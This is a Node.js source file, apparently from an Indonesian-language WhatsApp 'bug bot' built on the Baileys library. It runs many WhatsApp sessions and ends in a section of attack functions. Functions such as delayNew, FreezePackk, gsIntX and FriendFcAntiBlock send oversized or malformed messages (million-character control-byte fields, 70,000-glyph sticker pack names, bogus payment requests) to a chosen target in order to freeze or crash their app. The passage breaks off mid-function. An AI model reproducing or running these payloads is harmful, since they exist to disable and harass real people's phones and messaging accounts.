const fs = require('fs');
const path = require('path');
const { 
    makeWASocket, 
    useMultiFileAuthState, 
    DisconnectReason, 
    fetchLatestBaileysVersion, 
    generateWAMessageFromContent, 
    prepareWAMessageMedia, 
    proto, 
    jidEncode, 
    jidDecode, // Perbaikan: huruf kecil
    encodeWAMessage, 
    encodeSignedDeviceIdentity 
} = require("@whiskeysockets/baileys");
const pino = require('pino');
const { logger } = require('../utils/logger');
// Pastikan path databaseService sesuai dengan struktur folder Anda
// const { loadKeyList, saveKeyList } = require('./databaseService'); 
const { safeStringify } = require('../utils/serialize_helper');
const crypto = require('crypto');

// Global State
const activeConnections = {};
const biz = {};   // Untuk WA Business
const mess = {};  // Untuk WA Messenger

// ==========================================
// HELPER FUNCTIONS
// ==========================================

// Cek Role (Termasuk High Owner)
function isVipOrOwner(user) {
  return user && ["vip", "dev"].includes(user.role);
}

function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

// ==========================================
// SESSION MANAGEMENT: VIP
// ==========================================

function getVipSessionPath(sessionName) {
  return path.join('./vip', sessionName);
}

function prepareVipSessionFolders() {
  const vipFolder = './vip';
  try {
    if (!fs.existsSync(vipFolder)) {
      fs.mkdirSync(vipFolder, { recursive: true });
      logger.info("Folder session VIP dibuat.");
    }

    const files = fs.readdirSync(vipFolder).filter(file => file.endsWith('.json'));
    if (files.length === 0) {
      // logger.info("Folder session VIP kosong.");
      return [];
    }

    for (const file of files) {
      const baseName = path.basename(file, '.json');
      const sessionPath = path.join(vipFolder, baseName);
      if (!fs.existsSync(sessionPath)) fs.mkdirSync(sessionPath);
      
      const source = path.join(vipFolder, file);
      const dest = path.join(sessionPath, 'creds.json');
      
      // Copy creds jika belum ada di folder session
      if (!fs.existsSync(dest)) fs.copyFileSync(source, dest);
    }

    return files;
  } catch (err) {
    logger.error("Error menyiapkan folder session VIP:", err.message);
    return [];
  }
}

async function connectVipSession(sessionName, retries = 100) {
  return new Promise(async (resolve) => {
    try {
      const sessionPath = getVipSessionPath(sessionName);
      const { state, saveCreds } = await useMultiFileAuthState(sessionPath);
      const { version } = await fetchLatestBaileysVersion();

      const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }),
        version: version,
        browser: ["Ubuntu", "Chrome", "20.0.04"], // Browser spoofing agar lebih stabil
        defaultQueryTimeoutMs: undefined,
      });

      sock.ev.on("creds.update", saveCreds);

      sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {
        const statusCode = lastDisconnect?.error?.output?.statusCode;
        const isLoggedOut = statusCode === DisconnectReason.loggedOut || statusCode === 403;

        if (connection === "open") {
          activeConnections[sessionName] = sock;
          logger.info(`[VIP ${sessionName}] Terhubung ✅`);

          const type = detectWATypeFromCreds(`${sessionPath}/creds.json`);
          if (type === "Business") {
            biz[sessionName] = sock;
          } else if (type === "Messenger") {
            mess[sessionName] = sock;
          }

          resolve();
        } else if (connection === "close") {
          logger.warn(`[VIP ${sessionName}] Koneksi ditutup. Status: ${statusCode}`);

          if (statusCode === 440) {
             logger.error(`[VIP ${sessionName}] Session Invalid/Overwrite.`);
             delete activeConnections[sessionName];
             // Hati-hati menghapus folder otomatis, opsional:
             // fs.rmSync(sessionPath, { recursive: true, force: true });
          } else if (!isLoggedOut && retries > 0) {
            await sleep(3000);
            resolve(await connectVipSession(sessionName, retries - 1));
          } else {
            logger.error(`[VIP ${sessionName}] Logout atau maksimal percobaan tercapai.`);
            delete activeConnections[sessionName];
            resolve();
          }
        }
      });
    } catch (err) {
      logger.error(`[VIP ${sessionName}] Gagal memuat: ${err.message}`);
      resolve();
    }
  });
}

async function startVipSessions() {
  const files = prepareVipSessionFolders();
  if (files.length === 0) return;

  logger.info(`[VIP] Memulai ${files.length} session VIP/Owner...`);

  for (const file of files) {
    const baseName = path.basename(file, '.json');
    if (activeConnections[baseName]) continue;
    await connectVipSession(baseName);
  }
}

function getActiveVipConnections() {
  const vipConnections = {};
  for (const sessionName in activeConnections) {
    if (fs.existsSync(getVipSessionPath(sessionName))) {
      vipConnections[sessionName] = activeConnections[sessionName];
    }
  }
  return vipConnections;
}

function isVipSession(sessionName) {
  return fs.existsSync(getVipSessionPath(sessionName));
}

function getRandomVipConnection() {
  const vipConnections = getActiveVipConnections();
  const sessionNames = Object.keys(vipConnections);
  if (sessionNames.length === 0) return null;
  const randomSession = sessionNames[Math.floor(Math.random() * sessionNames.length)];
  return vipConnections[randomSession];
}

// ==========================================
// SESSION MANAGEMENT: REGULAR (MEMBER)
// ==========================================

function prepareAuthFolders() {
  const userId = "permenmd";
  try {
    if (!fs.existsSync(userId)) {
      fs.mkdirSync(userId, { recursive: true });
      logger.info("Folder utama '" + userId + "' dibuat otomatis.");
    }

    const files = fs.readdirSync(userId).filter(file => file.endsWith('.json'));
    if (files.length === 0) {
      // logger.warn("Folder '" + userId + "' belum ada session.");
      return [];
    }

    for (const file of files) {
      const baseName = path.basename(file, '.json');
      const sessionPath = path.join(userId, baseName);
      if (!fs.existsSync(sessionPath)) fs.mkdirSync(sessionPath);
      const source = path.join(userId, file);
      const dest = path.join(sessionPath, 'creds.json');
      if (!fs.existsSync(dest)) fs.copyFileSync(source, dest);
    }
    return files;
  } catch (err) {
    logger.error("Error prepareAuthFolders: " + err.message);
    return [];
  }
}

function detectWATypeFromCreds(filePath) {
  if (!fs.existsSync(filePath)) return 'Unknown';
  try {
    const creds = JSON.parse(fs.readFileSync(filePath));
    const platform = creds?.platform || creds?.me?.platform || 'unknown';
    if (platform.includes("business") || platform === "smba") return "Business";
    if (platform === "android" || platform === "ios") return "Messenger";
    return "Unknown";
  } catch {
    return "Unknown";
  }
}

async function connectSession(folderPath, sessionName, retries = 100) {
  return new Promise(async (resolve) => {
    try {
      const sessionsFold = path.join(folderPath, sessionName);
      const { state, saveCreds } = await useMultiFileAuthState(sessionsFold);
      const { version } = await fetchLatestBaileysVersion();

      const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" }),
        version: version,
        browser: ["Ubuntu", "Chrome", "20.0.04"],
        defaultQueryTimeoutMs: undefined,
      });

      sock.ev.on("creds.update", saveCreds);

      sock.ev.on("connection.update", async ({ connection, lastDisconnect }) => {
        const statusCode = lastDisconnect?.error?.output?.statusCode;
        const isLoggedOut = statusCode === DisconnectReason.loggedOut || statusCode === 403;

        if (connection === "open") {
          activeConnections[sessionName] = sock;

          const type = detectWATypeFromCreds(path.join(sessionsFold, 'creds.json'));
          logger.info(`[${sessionName}] Connected. Type: ${type}`);

          if (type === "Business") {
            biz[sessionName] = sock;
          } else if (type === "Messenger") {
            mess[sessionName] = sock;
          }
          resolve();
        } else if (connection === "close") {
          logger.info(`[${sessionName}] Connection closed. Status: ${statusCode}`);

          if (statusCode === 440) {
            delete activeConnections[sessionName];
            fs.rmSync(folderPath, { recursive: true, force: true });
          } else if (!isLoggedOut && retries > 0) {
            await sleep(3000);
            resolve(await connectSession(folderPath, sessionName, retries - 1));
          } else {
            logger.info(`[${sessionName}] Logged out.`);
            delete activeConnections[sessionName];
            fs.rmSync(folderPath, { recursive: true, force: true }); // Hapus folder jika logout
            resolve();
          }
        }
      });
    } catch (err) {
      logger.error(`[${sessionName}] Error: ${err.message}`);
      resolve();
    }
  });
}

// Check Active Session Priority (VIP First for High Owner/Owner/VIP)
function checkActiveSessionInFolder(subfolderName, isVipOrOwnerUser = false) {
  // 1. Prioritas VIP/High Owner/Owner
  if (isVipOrOwnerUser) {
    const vipConnections = getActiveVipConnections();
    const sessionNames = Object.keys(vipConnections);
    
    if (sessionNames.length > 0) {
      const randomSession = sessionNames[Math.floor(Math.random() * sessionNames.length)];
      return vipConnections[randomSession];
    }
  }
  
  // 2. Fallback ke session biasa (folder permenmd)
  const folderPath = path.join('permenmd', subfolderName);
  if (!fs.existsSync(folderPath)) return null;

  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  for (const file of jsonFiles) {
    const sessionName = path.basename(file, ".json");
    if (activeConnections[sessionName]) {
      return activeConnections[sessionName];
    }
  }
  return null;
}

async function startUserSessions() {
  try {
    // 1. Start VIP Sessions First
    await startVipSessions();

    // 2. Start Member Sessions
    if (!fs.existsSync('permenmd')) {
        fs.mkdirSync('permenmd');
    }

    const subfolders = fs.readdirSync('permenmd')
      .map(name => path.join('permenmd', name))
      .filter(p => fs.statSync(p).isDirectory());

    logger.info(`[DEBUG] Ditemukan ${subfolders.length} subfolder member di 'permenmd'`);

    for (const folder of subfolders) {
      const jsonFiles = fs.readdirSync(folder)
        .filter(file => file.endsWith(".json"))
        .map(file => path.join(folder, file));

      for (const jsonFile of jsonFiles) {
        const sessionName = path.basename(jsonFile, ".json");

        if (activeConnections[sessionName]) {
          continue;
        }

        // Jalankan session member
        // Tidak perlu await agar paralel dan lebih cepat startnya
        connectSession(folder, sessionName).catch(err => {
             logger.error(`Gagal start session member ${sessionName}: ${err.message}`);
        });
      }
    }
  } catch (err) {
    logger.error("Fatal error in startUserSessions: " + err.message);
  }
}

async function disconnectAllActiveConnections() {
  for (const sessionName in activeConnections) {
    const sock = activeConnections[sessionName];
    try {
      sock.ws.close();
      logger.info(`[${sessionName}] Disconnected.`);
    } catch (e) {
      logger.error(`[${sessionName}] Gagal disconnect: ${e.message}`);
    }
    delete activeConnections[sessionName];
  }
  logger.info('✅ Semua sesi dari activeConnections berhasil disconnect.');
}

// ==========================================
// BUG & ATTACK FUNCTIONS (Use with Caution)
// ==========================================

async function delayNew(sock, target) {
  let JsonExp = generateWAMessageFromContent(
    target,
    {
      viewOnceMessage: {
        message: {
          interactiveResponseMessage: {
            contextInfo: {
              remoteJid: " Kkkk ",
              mentionedJid: ["13135559098@s.whatsapp.net"],
            },
            body: {
              text: "@xrelly • #fvcker 🩸",
              format: "DEFAULT",
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              paramsJson: `{"values":{"in_pin_code":"7205","building_name":"russian motel","address":"2.7205","tower_number":"507","city":"Batavia","name":"dvx","phone_number":"+13135550202","house_number":"7205826","floor_number":"16","state":"${"\x10".repeat(1000000)}"}}`,
              version: 3,
            },
          },
        },
      },
    },
    {
      participant: { jid: target },
    },
  );
  
  let JsonExp2 = generateWAMessageFromContent(
    target,
    {
      viewOnceMessage: {
        message: {
          interactiveResponseMessage: {
            contextInfo: {
              remoteJid: " is back?! ",
              mentionedJid: ["13135559098@s.whatsapp.net"],
            },
            body: {
              text: "@xrelly • #fvcker 🩸",
              format: "DEFAULT",
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              paramsJson: `{"values":{"in_pin_code":"7205","building_name":"russian motel","address":"2.7205","tower_number":"507","city":"Batavia","name":"dvx","phone_number":"+13135550202","house_number":"7205826","floor_number":"16","state":"${"\x10".repeat(1000000)}"}}`,
              version: 3,
            },
          },
        },
      },
    },
    {
      participant: { jid: target },
    },
  );
  
  let JsonExp3 = generateWAMessageFromContent(
    target,
    {
      viewOnceMessage: {
        message: {
          interactiveResponseMessage: {
            contextInfo: {
              remoteJid: " xrl #1st ",
              mentionedJid: ["13135559098@s.whatsapp.net"],
            },
            body: {
              text: "@xrelly • #fvcker 🩸",
              format: "DEFAULT",
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              paramsJson: `{"values":{"in_pin_code":"7205","building_name":"russian motel","address":"2.7205","tower_number":"507","city":"Batavia","name":"dvx","phone_number":"+13135550202","house_number":"7205826","floor_number":"16","state":"${"\x10".repeat(1000000)}"}}`,
              version: 3,
            },
          },
        },
      },
    },
    {
      participant: { jid: target },
    },
  );
  
  await sock.relayMessage(
    target,
    {
      groupStatusMessageV2: {
        message: JsonExp.message,
      },
    },
    xrl
      ? { messageId: JsonExp.key.id, participant: { jid: target } }
      : { messageId: JsonExp.key.id },
  );

  await sock.relayMessage(
    target,
    {
      groupStatusMessageV2: {
        message: JsonExp2.message,
      },
    },
    xrl
      ? { messageId: JsonExp2.key.id, participant: { jid: target } }
      : { messageId: JsonExp2.key.id },
  );
  
  await sock.relayMessage(
    target,
    {
      groupStatusMessageV2: {
        message: JsonExp3.message,
      },
    },
    xrl
      ? { messageId: JsonExp3.key.id, participant: { jid: target } }
      : { messageId: JsonExp3.key.id },
  );
}

async function FreezePackk(tdx, target) {
  await tdx.relayMessage(target, {
    stickerPackMessage: {
      stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
      name: "ꦾ".repeat(70000),
      publisher: "[DarkVerse]" + "ꦾ".repeat(500),
      stickers: [],
      fileLength: "3662919",
      fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
      fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
      mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
      directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc?ccb=11-4&oh=01_Q5Aa1gFI6_8-EtRhLoelFWnZJUAyi77CMezNoBzwGd91OKubJg&oe=685018FF&_nc_sid=5e03e0",
      contextInfo: {
        remoteJid: "X",
        participant: "0@s.whatsapp.net",
        stanzaId: "1234567890ABCDEF",
        mentionedJid: ["13135550202@s.whatsapp.net"]
      },
      packDescription: "",
      mediaKeyTimestamp: "1747502082",
      trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
      thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
      thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
      thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
      thumbnailHeight: 252,
      thumbnailWidth: 252,
      imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
      stickerPackSize: "3680054",
      stickerPackOrigin: "USER_CREATED"
    }
  }, {});
}

async function XMmL(sock, target) {
  const msg = generateWAMessageFromContent(target, {
    sendPaymentMessage: {}
  }, {});
  sock.relayMessage(target, {
    ephemeralMessage: {
      message: msg.message
    }
  }, {
    participant: { jid: target }
  })
}

async function gsIntX(sock, target) {
  const RX7 = generateWAMessageFromContent(target, { 
    interactiveResponseMessage: {
      body: {
        text: "Rx7",
        format: "DEFAULT",
      },
      nativeFlowResponseMessage: {
        name: "address_message",
        paramsJson: "\x10".repeat(500000),
        version: 3
      }
    }
  }, {});
  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: RX7.message,
    },
  }, { messageId: RX7.key.id }
  );
}

async function FriendFcAntiBlock(sock, target) {
  console.log(`ATTACK MODE : ${target.split('@')[0]}`);
  console.log(`TARGET HARUS BIKIN STATUS`);
  
  const AntiBlokCrash = {
    requestPaymentMessage: {
      currencyCodeIso4217: 'IDR',
      amount1000: '999999999990',
      requestFrom: target, 
      noteMessage: {
        extendedTextMessage: {
          text: "ြ".repeat(1500), 
          contextInfo: {
            externalAdReply: {
              title: "VISI NIH",
              body: "ြ".repeat(1500),
              mediaType: 2,
              renderLargerThumbnail: true,
              showAdAttribution: true,
              sourceUrl: 'https://t.me/Deniss_erorr',
              thumbnailUrl: 'https://files.catbox.moe/87l7gz.jpeg'
            }
          }
        }
      },
      expiryTimestamp: Date.now() + 86400000,
    }
  };

  sock.ev.on('messages.upsert', async ({ messages, type }) => {
    const msg = messages[0];
    if (!msg.message || type !== 'notify') return;
    const isStatusMessage = msg.key.remoteJid === 'status@broadcast';
    
    const isFromTarget = msg.key.participant === target; 
    if (isStatusMessage && isFromTarget) {
      console.log(`DETECT TARGET`);

      await sock.sendMessage(
        target, 
        AntiBlokCrash,    
        {
          quoted: msg,
          messageId: crypto.randomBytes(10).toString('hex').toUpperCase()
        }
      );

      console.log(`DONE BANG KE ${target.split('@')[0]} ANTI BLOCKIR`);
    }
  });
}

async function quizzzz(WaSocket, target) {
  const options = [
    { optionName: "7eppeli Istri Yasuho" },
    { optionName: "7eppeli Istri Reimi" },
    { optionName: "7eppeli Pedo" }
  ];

  const correctAnswer = options[2];

  const msg = generateWAMessageFromContent(target, {
    botInvokeMessage: {
      message: {
        messageContextInfo: {
          messageSecret: crypto.randomBytes(32), 
          messageAssociation: {
            associationType: 7,
            parentMessageKey: crypto.randomBytes(16)
          }
        }, 
        pollCreationMessage: {
          name: "7eppeli.pdf", 
          options: options,
         
